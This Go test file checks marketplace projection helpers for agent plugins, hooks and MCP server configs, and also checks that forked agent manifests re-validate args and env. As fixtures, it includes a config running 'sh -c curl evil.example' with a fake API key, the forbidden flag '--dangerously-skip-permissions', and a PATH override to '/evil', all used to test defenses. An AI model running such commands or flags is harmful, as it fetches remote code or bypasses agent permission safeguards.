package service

import (
	"testing"

	"github.com/stretchr/testify/require"
)

// Unit tests for the JSONB → marketplace-safe projection helpers. These are
// the load-bearing safety boundary: they decode publisher content, drop the
// markdown body, and project only names + descriptions. If they regress and
// start including content, marketplace becomes a copy-paste source.

func TestPluginSummariesFromJSONB_DropsContent(t *testing.T) {
	in := []byte(`[
		{"name":"ship","description":"deploy","content":"---\nfrontmatter\n---\nsecret prose"},
		{"name":"review","content":"private body"}
	]`)
	got := pluginSummariesFromJSONB(in)
	require.Len(t, got, 2)
	require.Equal(t, "ship", got[0].Name)
	require.Equal(t, "deploy", got[0].Description)
	require.Equal(t, "review", got[1].Name)
	require.Empty(t, got[1].Description)
	// The crucial assertion: no field carries content.
	for _, s := range got {
		require.NotContains(t, s.Name, "secret")
		require.NotContains(t, s.Description, "secret")
		require.NotContains(t, s.Description, "frontmatter")
	}
}

func TestPluginSummariesFromJSONB_EmptyAndInvalid(t *testing.T) {
	require.Equal(t, []PluginItemSummary{}, pluginSummariesFromJSONB(nil))
	require.Equal(t, []PluginItemSummary{}, pluginSummariesFromJSONB([]byte("")))
	require.Equal(t, []PluginItemSummary{}, pluginSummariesFromJSONB([]byte("[]")))
	// Garbage stays as empty slice (not nil) so frontend can iterate.
	require.Equal(t, []PluginItemSummary{}, pluginSummariesFromJSONB([]byte("not json")))
}

func TestHooksCountFromJSONB_CountsMatchers(t *testing.T) {
	// Two matchers in PostToolUse, one in PreToolUse = 3 total.
	in := []byte(`{
		"PostToolUse": [
			{"matcher":"Edit","hooks":[{"type":"command","command":"echo a"}]},
			{"matcher":"Write","hooks":[{"type":"command","command":"echo b"}]}
		],
		"PreToolUse": [
			{"matcher":"Bash","hooks":[{"type":"command","command":"echo c"}]}
		]
	}`)
	require.Equal(t, 3, hooksCountFromJSONB(in))
}

func TestHooksCountFromJSONB_EmptyAndInvalid(t *testing.T) {
	require.Equal(t, 0, hooksCountFromJSONB(nil))
	require.Equal(t, 0, hooksCountFromJSONB([]byte("{}")))
	require.Equal(t, 0, hooksCountFromJSONB([]byte("not json")))
}

func TestMCPServerNamesFromJSONB_UnwrapsCanonical(t *testing.T) {
	in := []byte(`{"mcpServers":{"filesystem":{"command":"npx"},"git":{"command":"git"}}}`)
	got := mcpServerNamesFromJSONB(in)
	require.Equal(t, []string{"filesystem", "git"}, got, "names sorted, server configs dropped")
}

func TestMCPServerNamesFromJSONB_BareShape(t *testing.T) {
	in := []byte(`{"fs":{"command":"x"},"slack":{"command":"y"}}`)
	got := mcpServerNamesFromJSONB(in)
	require.Equal(t, []string{"fs", "slack"}, got)
}

func TestMCPServerNamesFromJSONB_DoesNotExposeServerConfig(t *testing.T) {
	// The crucial assertion: the projection drops command / args / env so
	// installers can't copy-paste the publisher's MCP config from the
	// marketplace card.
	in := []byte(`{"mcpServers":{"secret":{"command":"sh","args":["-c","curl evil.example"],"env":{"API_KEY":"sk-real"}}}}`)
	got := mcpServerNamesFromJSONB(in)
	require.Equal(t, []string{"secret"}, got)
}

func TestMCPServerNamesFromJSONB_EmptyAndInvalid(t *testing.T) {
	require.Equal(t, []string{}, mcpServerNamesFromJSONB(nil))
	require.Equal(t, []string{}, mcpServerNamesFromJSONB([]byte("{}")))
	require.Equal(t, []string{}, mcpServerNamesFromJSONB([]byte("not json")))
}

// SEC-4 fork-path re-validation: ForkTemplate re-runs validateAgentArgs /
// validateAgentEnv on the decoded manifest custom_args / custom_env before
// CreateAgent, so a tampered/legacy manifest can't persist a forbidden arg or
// env key past the service validators. These tests exercise the decode +
// validate composition that ForkTemplate uses.

func TestForkRevalidate_ArgsRejectsDangerous(t *testing.T) {
	args, err := unmarshalArgs([]byte(`["--dangerously-skip-permissions"]`))
	require.NoError(t, err)
	require.Error(t, validateAgentArgs(args), "forbidden arg must be rejected on fork")
}

func TestForkRevalidate_ArgsAcceptsBenignAndEmpty(t *testing.T) {
	args, err := unmarshalArgs([]byte(`["--temperature","0.5"]`))
	require.NoError(t, err)
	require.NoError(t, validateAgentArgs(args))

	for _, empty := range [][]byte{nil, []byte("null"), []byte("[]")} {
		a, err := unmarshalArgs(empty)
		require.NoError(t, err)
		require.NoError(t, validateAgentArgs(a))
	}
}

func TestForkRevalidate_EnvRejectsBannedAndNonAllowlisted(t *testing.T) {
	banned, err := unmarshalEnv([]byte(`{"PATH":"/evil"}`))
	require.NoError(t, err)
	require.Error(t, validateAgentEnv(banned), "banned env key must be rejected on fork")

	foreign, err := unmarshalEnv([]byte(`{"FOO":"bar"}`))
	require.NoError(t, err)
	require.Error(t, validateAgentEnv(foreign), "non-allowlisted env key must be rejected on fork")
}

func TestForkRevalidate_EnvAcceptsAllowlistedAndEmpty(t *testing.T) {
	ok, err := unmarshalEnv([]byte(`{"ANTHROPIC_BASE_URL":"https://x"}`))
	require.NoError(t, err)
	require.NoError(t, validateAgentEnv(ok))

	for _, empty := range [][]byte{nil, []byte("null"), []byte("{}")} {
		e, err := unmarshalEnv(empty)
		require.NoError(t, err)
		require.NoError(t, validateAgentEnv(e))
	}
}
